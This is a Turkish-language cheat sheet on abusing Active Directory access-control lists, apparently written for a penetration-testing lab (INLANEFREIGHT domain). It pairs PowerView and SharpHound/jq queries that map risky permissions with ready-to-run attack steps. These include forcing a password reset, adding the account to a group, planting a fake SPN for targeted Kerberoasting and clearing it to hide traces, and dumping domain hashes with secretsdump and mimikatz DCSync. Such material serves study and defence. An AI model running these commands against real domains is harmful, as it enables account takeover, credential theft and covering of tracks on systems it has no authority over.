# Access Control List (ACL) İstismarı
<img width="975" height="452" alt="image" src="https://github.com/user-attachments/assets/17d9ea44-b8ff-4610-928d-b7f608798107" />

## PowerView İçe Aktarma (Import)
```powershell
Import-Module .\PowerView.ps1
Get-Module ActiveDirectory

SharpHound.exe --CollectionMethods All --Domain domain.com --OutputDirectory C:\Users\htb-student\Desktop\bloodhound
```

## Tüm Domain Keşfi (Enumeration)
```powershell
# Tüm domain nesnelerinin ACL haritası
Get-DomainObjectAcl -ResolveGUIDs | Select ObjectDN,ActiveDirectoryRights,IdentityReference
```
```bash
# SharpHound sonucu
cat *_users.json *_computers.json *_groups.json | jq -r '
  (if type == "array" then .[] elif .data then .data[] else empty end)
  | select(. != null)
  | .Properties.name as $target
  | (.Acls // empty)[]
  | select(. != null)
  | [$target, .RightName, .PrincipalName]
  | @tsv
' 2>/dev/null
```
```powershell
# Riskli Yetkiler
Get-DomainObjectAcl -ResolveGUIDs | ? { $_.ActiveDirectoryRights -match "GenericAll|GenericWrite|WriteDacl|WriteOwner|Owner|DeleteChild" } | ft ObjectDN,ActiveDirectoryRights,IdentityReference -AutoSize
```
```bash
# SharpHound sonucu
jq -rs '
  [.[][]]
  | (if type == "array" then .[] else empty end)
  | select(. != null)
  | .Properties.name as $target
  | (.Acls // empty)[]
  | select(. != null)
  | select(.RightName // "" | test("GenericAll|GenericWrite|WriteDacl|WriteOwner|DeleteChild"; "i"))
  | [$target, .RightName, .PrincipalName]
  | @tsv
' *.json 2>/dev/null
```

## Tüm Kullanıcıların Belirli Bir Kullanıcı Üzerindeki ACL'leri
```powershell
# Tek Kullanıcı (Single User)
Get-ObjectAcl -Identity <USER> -ResolveGUIDs | ? { $_.ActiveDirectoryRights -match "GenericAll|WriteDacl|WriteOwner|GenericWrite" }

# Tüm kullanıcıların diğer kullanıcılar üzerindeki ACL'leri
Get-DomainUser | ForEach-Object { Get-ObjectAcl -Identity $_.SamAccountName -ResolveGUIDs } | ? {
    ($_.ActiveDirectoryRights -match "GenericAll|WriteDacl|WriteOwner|GenericWrite") -and
    ($_.IdentityReference -notmatch "Domain Admins|Enterprise Admins|SYSTEM|Admins")
} | Select ObjectDN, ActiveDirectoryRights, IdentityReference
```
```bash
# SharpHound sonucu
jq -r --arg user "<USER>@DOMAIN.LOCAL" '
  (if .data then .data[] elif type == "array" then .[] else empty end)
  | select(. != null)
  | select((.Properties.name // "") == $user)
  | (.Acls // empty)[]
  | select(. != null)
  | select(.RightName // "" | test("GenericAll|WriteDacl|WriteOwner|GenericWrite"; "i"))
  | [.PrincipalName, .RightName]
  | @tsv
' users.json 2>/dev/null
```

## Bir Grubun ACL'leri
```powershell
Get-ObjectAcl -Identity "<GROUP NAME>" -ResolveGUIDs
```
```bash
# SharpHound sonucu
jq -r --arg grp "<GROUP_NAME>@DOMAIN.LOCAL" '
  (if .data then .data[] elif type == "array" then .[] else empty end)
  | select(. != null)
  | select((.Properties.name // "") == $grp)
  | (.Acls // empty)[]
  | select(. != null)
  | [.PrincipalName, .RightName]
  | @tsv
' groups.json 2>/dev/null
```

## Bir Kullanıcının Tüm Gruplar Üzerindeki ACL'leri
```powershell
$userSID = (Get-DomainUser -Identity "<USER>").userPrincipalName
Get-DomainGroup | ForEach-Object {
    $groupName = $_.Name
    Get-ObjectAcl -Identity $_.DistinguishedName -ResolveGUIDs | ? {
        ($_.IdentityReference -match $userSID) -and
        ($_.ActiveDirectoryRights -match "GenericAll|WriteDacl|WriteOwner|GenericWrite|AddMember")
    } | Select-Object @{Name="ModifiableGroup";Expression={$groupName}}, 
        ActiveDirectoryRights
}
```
```bash
# SharpHound sonucu
jq -r --arg user "<USER>@DOMAIN.LOCAL" '
  (if .data then .data[] elif type == "array" then .[] else empty end)
  | select(. != null)
  | .Properties.name as $group
  | (.Acls // empty)[]
  | select(. != null)
  | select((.PrincipalName // "") | contains($user))
  | select(.RightName // "" | test("GenericAll|WriteDacl|WriteOwner|GenericWrite|AddMember"; "i"))
  | [$group, .RightName]
  | @tsv
' groups.json 2>/dev/null
```

## Bir Kullanıcının Belirli Bir Grup Üzerindeki Yetkileri
```powershell
Get-ObjectAcl -Identity "Help Desk Level 1" -ResolveGUIDs |
? { $_.IdentityReference -match "damundsen" }
```
```bash
# SharpHound sonucu
jq -r --arg group "HELP DESK LEVEL 1@DOMAIN.LOCAL" --arg user "DAMUNDSEN@DOMAIN.LOCAL" '
  (if .data then .data[] elif type == "array" then .[] else empty end)
  | select(. != null)
  | select((.Properties.name // "") == $group)
  | (.Acls // empty)[]
  | select(. != null)
  | select((.PrincipalName // "") == $user)
  | [$user, "has", .RightName, "over", $group]
  | @tsv
' groups.json 2>/dev/null
```

## Bir Kullanıcının Üye Olduğu Grupları Görüntüleme
```powershell
# Doğrudan üye olduğu grupları görmek için
Get-DomainGroup -MemberIdentity "adunn" | Select-Object Name, DistinguishedName

(Get-ADUser -Identity adunn -Properties MemberOf).MemberOf
```

## Extended Right Arama (User-Force-Change-Password)
```powershell
Get-ADObject `
-SearchBase "CN=Extended-Rights,$((Get-ADRootDSE).ConfigurationNamingContext)" `
-LDAPFilter "(name=*Force*)" `
-Properties rightsGuid |
Select Name,DisplayName,RightsGuid
```
```bash
# SharpHound sonucu
jq -r '
  (if .data then .data[] elif type == "array" then .[] else empty end)
  | select(. != null)
  | .Properties.name as $target
  | (.Acls // empty)[]
  | select(. != null)
  | select((.RightName // "") == "ForceChangePassword")
  | [.PrincipalName, " can RESET password of ", $target]
  | @tsv
' users.json 2>/dev/null
```

## Belirli Bir Bilgisayarda veya Tüm Bilgisayarlarda Riskli ACL'leri Bulma
```powershell
Get-DomainComputer | ForEach-Object {
    $computerName = $_.Name
    Get-ObjectAcl -Identity $_.DistinguishedName -ResolveGUIDs | ? {
        ($_.ActiveDirectoryRights -match "GenericAll|GenericWrite|WriteDacl|WriteOwner") -and
        ($_.IdentityReference -notmatch "Domain Admins|Enterprise Admins|SYSTEM")
    } | Select-Object @{Name="TargetComputer";Expression={$computerName}}, 
        IdentityReference, 
        ActiveDirectoryRights
} | ft -AutoSize
```
```bash
# SharpHound sonucu
jq -r '
  (if .data then .data[] elif type == "array" then .[] else empty end)
  | select(. != null)
  | .Properties.name as $pc
  | (.Acls // empty)[]
  | select(. != null)
  | select(.RightName // "" | test("GenericAll|GenericWrite|WriteDacl|WriteOwner"; "i"))
  | select(.PrincipalName // "" | test("Admins|SYSTEM"; "i") | not)
  | [$pc, .RightName, .PrincipalName]
  | @tsv
' computers.json 2>/dev/null
```

## OU Üzerinde Nesne Oluşturma veya GPO Manipülasyonu Yetkilerini Bulma
```powershell
Get-DomainOU | ForEach-Object {
    $ouName = $_.Name
    Get-ObjectAcl -Identity $_.DistinguishedName -ResolveGUIDs | ? {
        ($_.ActiveDirectoryRights -match "CreateChild|WriteDacl|WriteProperty") -and
        ($_.IdentityReference -notmatch "Domain Admins|SYSTEM")
    } | Select-Object @{Name="TargetOU";Expression={$ouName}}, 
        IdentityReference, 
        ActiveDirectoryRights,
        @{Name="AccessType";Expression={if($_.ActiveDirectoryRights -match "CreateChild"){"Object Creation"}else{"Possible GPO Link Abuse"}}}
```
```bash
# SharpHound sonucu
jq -r '
  (if .data then .data[] elif type == "array" then .[] else empty end)
  | select(. != null)
  | .Properties.name as $ou
  | (.Acls // empty)[]
  | select(. != null)
  | select(.RightName // "" | test("CreateChild|WriteDacl|WriteProperty"; "i"))
  | select(.PrincipalName // "" | test("Admins|SYSTEM"; "i") | not)
  | [$ou, .RightName, .PrincipalName]
  | @tsv
' ous.json 2>/dev/null
```

## Domain Root ACL
```powershell
Get-DomainObjectAcl -ResolveGUIDs | ? {
    ($_.ObjectDN -match "^DC=") -and
    ($_.ActiveDirectoryRights -match "ExtendedRight") -and
    ($_.ObjectAceType -match "DS-Replication-Get-Changes|DS-Replication-Get-Changes-All")
} | Select-Object IdentityReference, ObjectAceType, ActiveDirectoryRights

Get-DomainObjectAcl -ResolveGUIDs | ? {
    ($_.ObjectDN -match "^DC=") -and
    ($_.ActiveDirectoryRights -match "GenericAll|WriteDacl|WriteOwner|All") -and
    ($_.IdentityReference -notmatch "Admins|SYSTEM|Enterprise Admins")
} | Select-Object ObjectDN, IdentityReference, ActiveDirectoryRights

Get-DomainObjectAcl -ResolveGUIDs | ? { ($_.ObjectDN -match "^DC=") -and ($_.ActiveDirectoryRights -match "WriteOwner") } |
Select-Object ObjectDN, IdentityReference, ActiveDirectoryRights
```
```bash
# SharpHound sonucu
jq -r '
  (if .data then .data[] elif type == "array" then .[] else empty end)
  | select(. != null)
  | (.Acls // empty)[]
  | select(. != null)
  | select(.RightName // "" | test("GetChanges"; "i"))
  | [.PrincipalName, .RightName]
  | @tsv
' domains.json 2>/dev/null
```

## SID Tabanlı Hedefli Arama
```powershell
$sid = (Get-DomainUser -Identity "username").objectsid

# Tüm domain genelinde bu SID'ye ait yetkileri doğrudan bulma
Get-DomainObjectAcl -ResolveGUIDs -PrincipalSID $sid | 
Select-Object ObjectDN, ActiveDirectoryRights, ObjectAceType
```
```bash
# SharpHound sonucu
SID="S-1-5-21-XXXX"   # değiştirin
jq -r --arg sid "$SID" '
  (if .data then .data[] elif type == "array" then .[] else empty end)
  | select(. != null)
  | .Properties.name as $target
  | (.Acls // empty)[]
  | select(. != null)
  | select((.PrincipalSID // "") == $sid)
  | [$target, .RightName]
  | @tsv
' *.json 2>/dev/null
```

## Bir Kullanıcının (USER1) Diğer Kullanıcılar Üzerindeki ACL'leri
```powershell
$User1SID = (Get-DomainUser -Identity "USER1").objectsid

Get-DomainUser | ForEach-Object {
    Get-DomainObjectAcl -Identity $_.DistinguishedName -PrincipalSID $User1SID -ResolveGUIDs
} | ? { $_.ActiveDirectoryRights -match "GenericAll|WriteProperty|WriteDacl|WriteOwner|All" } | 
Select-Object ObjectDN, ActiveDirectoryRights, @{Name="TargetType";Expression={"User"}}
```
```bash
# SharpHound sonucu
jq -r --arg u1 "USER1@DOMAIN.LOCAL" '
  (if .data then .data[] elif type == "array" then .[] else empty end)
  | select(. != null)
  | .Properties.name as $target
  | (.Acls // empty)[]
  | select(. != null)
  | select((.PrincipalName // "") == $u1)
  | select(.RightName // "" | test("GenericAll|WriteProperty|WriteDacl|WriteOwner|All"; "i"))
  | [$u1, " controls ", $target, " via ", .RightName]
  | @tsv
' users.json 2>/dev/null
```

## Bir Kullanıcının (USER1) Diğer Bir Kullanıcı (USER2) Üzerindeki ACL'leri
```powershell
$User1SID = (Get-DomainUser -Identity "USER1").objectsid

Get-DomainObjectAcl -Identity "USER2" -ResolveGUIDs | 
? { $_.SecurityIdentifier -eq $User1SID } | 
Select-Object ObjectDN, ActiveDirectoryRights, ObjectAceType
```
```bash
# SharpHound
jq -r --arg u1 "USER1@DOMAIN.LOCAL" --arg u2 "USER2@DOMAIN.LOCAL" '
  (if .data then .data[] elif type == "array" then .[] else empty end)
  | select(. != null)
  | select((.Properties.name // "") == $u2)
  | (.Acls // empty)[]
  | select(. != null)
  | select((.PrincipalName // "") == $u1)
  | [$u1, " has ", .RightName, " over ", $u2]
  | @tsv
' users.json 2>/dev/null
```

## ACL Analizi (Grup Üyelikleri Dahil)
```powershell
$targetUser = "USER1"
$userObj = Get-DomainUser -Identity $targetUser
$UserSID = $userObj.objectsid

# Kullanıcının hem kendi SID değerini hem de üye olduğu tüm grupların SID değerlerini topluyoruz
$allSIDs = Get-DomainGroup -MemberIdentity $targetUser | Select-Object -ExpandProperty objectsid
$allSIDs += $UserSID

# Hedef kullanıcı (adunn) üzerinde bu SID'lerden herhangi birinin yetkisi var mı?
Get-DomainObjectAcl -Identity "adunn" -ResolveGUIDs | 
? { $allSIDs -contains $_.SecurityIdentifier } | 
Select-Object @{Name="Grantor";Expression={$targetUser}}, ObjectDN, ActiveDirectoryRights, SecurityIdentifier
```
```bash
# SharpHound
jq -r --arg name "USER1@DOMAIN.LOCAL" '
  (if .data then .data[] elif type == "array" then .[] else empty end)
  | select(. != null)
  | select((.Properties.name // "") == $name)
  | .Properties.name as $un
  | (.Acls // empty)[]
  | select(. != null)
  | select((.PrincipalName // "") == $un)
  | [.RightName]
  | @tsv
' *.json 2>/dev/null
```

## Diğer Kullanıcıların Belirli Bir Kullanıcı (<USER1>) Üzerindeki ACL'leri
```powershell
Get-DomainObjectAcl -Identity "<USER1>" -ResolveGUIDs | ? { 
    $_.ActiveDirectoryRights -match "GenericAll|WriteProperty|WriteDacl|GenericWrite|AllExtendedRights" -and
    $_.IdentityReference -notmatch "Domain Admins|Enterprise Admins|SYSTEM"
} | Select-Object IdentityReference, ActiveDirectoryRights, ObjectAceType, IsInherited | ft -AutoSize
```
## SID Dönüştürme
```powershell
"S-1-5-21-...", "S-1-5-21-..." | ForEach-Object { 
    ConvertFrom-SID $_ | Select-Object @{N="SID";E={$_}}, @{N="Name";E={(Get-DomainObject -Identity $_).Name}}
}
```

## Grup Üyelerinin Hızlı Analizi
```powershell
Get-DomainGroupMember -Identity "Help Desk Level 1" | Select-Object MemberName, MemberDistinguishedName, MemberObjectClass
```

## Extended Rights Manuel Analizi (GUID Eşleme)
```powershell
function Get-ExtendedRightName {
    param($guid)
    Get-ADObject -SearchBase "CN=Extended-Rights,$((Get-ADRootDSE).ConfigurationNamingContext)" `
    -Filter "rightsGuid -eq '$guid'" -Properties DisplayName | Select-Object -ExpandProperty DisplayName
}

# Kullanımı:
Get-ExtendedRightName -guid "00299570-246d-11d0-a768-00aa006e0529"
```

## Grup → MemberOf Zincir Analizi
```powershell
Get-DomainGroup -Identity "Help Desk Level 1" | Get-DomainGroupMemberOf -Flatten | Select-Object Name, DistinguishedName
```

## Otomatik Keşif (Auto Discovery)
```powershell
Find-InterestingDomainAcl -ResolveGUIDs | ? { 
    $_.IdentityReference -notmatch "Admins|SYSTEM|Exchange" 
} | Select-Object ObjectDN, IdentityReference, ActiveDirectoryRights | Out-GridView
```

## Impacket ile LDAP ACL Keşfi
```bash
# DA ile secretsdump + ACL ayrıştırma
secretsdump.py domain/admin@dc-ip -just-dc

# ldapdomaindump (tüm ACL'ler)
ldapdomaindump -u 'domain\user' -p 'pass' dc-ip /tmp/ldapdump/
grep -r "GenericAll\|WriteDacl" /tmp/ldapdump/
```

## ACL Yetki Maskeleri ve İstismar Yöntemleri
```text

0x00000001  | CreateChild        | Alt nesne oluşturma (user/computer/OU oluşturma, RBCD için makine hesabı)
0x00000002  | DeleteChild        | Alt nesne silme (DoS, GPO veya yönetici hesabı silme)
0x00000004  | ListChildren       | Alt nesneleri görüntüleme (Keşif)
0x00000008  | Self               | Doğrulanmış yazmalar (ör. belirli durumlarda SPN veya özel öznitelik değişiklikleri)
0x00000010  | ReadProperty       | Öznitelikleri okuma (SPN, LAPS, delegasyon bilgisi)
0x00000020  | WriteProperty      | Öznitelik değiştirme (SPN ekleme → targeted Kerberoasting, RBCD, grup üyesi düzenleme)
0x00000040  | DeleteTree         | Alt ağacı silme (yapısal DoS)
0x00000080  | ListObject         | Gizli nesneleri görüntüleme (Gelişmiş keşif)
0x00000100  | ExtendedRight      | Özel yetkiler (ResetPassword, DCSync – GUID değerine bağlıdır)
0x00010000  | Delete             | Nesneyi silme (Yönetici hesabı / GPO silme)
0x00020000  | ReadControl        | Güvenlik tanımlayıcısını (Security Descriptor) okuma (ACL keşfi)
0x00040000  | WriteDacl          | ACL değiştirme (kendine yetki ekleyerek yetki yükseltme)
0x00080000  | WriteOwner         | Nesne sahibini değiştirme (devralma → ardından WriteDacl ile tam kontrol)
0x10000000  | GenericAll         | Tam kontrol (ResetPass, ACL değişikliği, DCSync, kalıcılık)
0x20000000  | GenericExecute     | Sınırlı yürütme yetkileri (pratik yetki yükseltme nadirdir)
0x40000000  | GenericWrite       | Birçok özniteliğe yazma (SPN ekleme → Kerberoasting, grup devralma, RBCD)
0x80000000  | GenericRead        | Geniş okuma yetkisi (Kerberoasting keşfi, korunmuyorsa LAPS okuma)

```

## ACL İstismar Taktikleri

### Hedef Arama (Keşif ve Numaralandırma)
```powershell
$CurrentSID = (Get-DomainUser -Identity $env:USERNAME).objectsid

Get-DomainObjectACL -ResolveGUIDs | ? {
    ($_.SecurityIdentifier -eq $CurrentSID) -and 
    ($_.ActiveDirectoryRights -match 'GenericAll' -or $_.ObjectAceType -match 'User-Force-Change-Password')
} | Select-Object ObjectDN, ActiveDirectoryRights, ObjectAceType | Out-GridView

# Veya

Find-InterestingDomainAcl -ResolveGUIDs | ? { $_.IdentityReferenceName -match "htb-student" } | Select-Object ObjectDN, ActiveDirectoryRights
```

### Parola Sıfırlama (İstismar)
```powershell
# 1. Adım: Yeni parolayı SecureString formatına dönüştürme
$NewPassword = ConvertTo-SecureString 'Pwn3d_by_ACLs!' -AsPlainText -Force

# 2. Adım: Parolayı sıfırlama (Set-DomainUserPassword bir PowerView fonksiyonudur)
Set-DomainUserPassword -Identity damundsen -AccountPassword $NewPassword -Verbose

# 3. Adım: Yeni kimlik bilgisi (Credential) nesnesi oluşturma
$damundsenCred = New-Object System.Management.Automation.PSCredential('INLANEFREIGHT\damundsen', $NewPassword)
```

<img width="894" height="464" alt="Screenshot 2026-03-07 163209" src="https://github.com/user-attachments/assets/098da167-3eb9-4148-9e00-24f1ba0906f6" />

### Grup Manipülasyonu (Yanal Hareket / Lateral Movement)
```powershell
# Gruba üye ekleme (damundsen kullanıcısının yetkisini kullanarak)
Add-DomainGroupMember -Identity 'Help Desk Level 1' -Members 'damundsen' -Credential $damundsenCred -Verbose

# Üyeliği doğrulama
Get-DomainGroupMember -Identity "Help Desk Level 1" | Select-Object MemberName | ? {$_.MemberName -match 'damundsen'}
```

### SPN Manipülasyonu ve Kerberoasting (Gizli Saldırı)
```powershell
# 1. Adım: Sahte SPN tanımlama
Set-DomainObject -Credential $damundsenCred -Identity adunn -SET @{serviceprincipalname='notahacker/LEGIT'} -Verbose

# 2. Adım: Rubeus ile hash çekme
.\Rubeus.exe kerberoast /user:adunn /nowrap

# 3. Adım: İz bırakmamak için SPN'i silme (Önemlidir!)
Set-DomainObject -Credential $damundsenCred -Identity adunn -Clear serviceprincipalname -Verbose
```

### Temizlik ve İzlerin Silinmesi (Cleanup)
```powershell
# Gruptan çıkarma
Remove-DomainGroupMember -Identity "Help Desk Level 1" -Members 'damundsen' -Credential $damundsenCred -Verbose

# Doğrulama
Get-DomainGroupMember -Identity "Help Desk Level 1" | Select-Object MemberName
```

### SID Değerinden Nesneye Ulaşma (Hızlı Arama)
```powershell
function Get-ObjectByRID {
    param($RID)
    Get-DomainObject -Properties samaccountname, objectsid | ? {$_.objectsid -like "*-$RID"}
}

# Kullanımı:
Get-ObjectByRID -RID 1105
```

## DCSync
```powershell
# Reversible Encryption Etkin Olan Kullanıcıları Bulma
Get-DomainUser -LDAPFilter "(userAccountControl:1.2.840.113556.1.4.803:=128)" | Select-Object samaccountname, useraccountcontrol, memberof

# Domain'de Kimlerin DCSync Yetkisine Sahip Olduğunu Arama
Get-DomainObjectAcl -ResolveGUIDs | ? {
    $_.ObjectAceType -match "DS-Replication-Get-Changes" -and
    $_.AccessControlType -eq "Allow"
} | Select-Object IdentityReference, ObjectAceType, ActiveDirectoryRights | ft -AutoSize
```
```bash
# Linux
secretsdump.py -outputfile inlanefreight_hashes -just-dc INLANEFREIGHT/adunn@172.16.5.5
```
```cmd
# Windows
runas /netonly /user:INLANEFREIGHT\adunn powershell
.\mimikatz.exe
lsadump::dcsync /domain:INLANEFREIGHT.LOCAL /user:INLANEFREIGHT\administrator
```






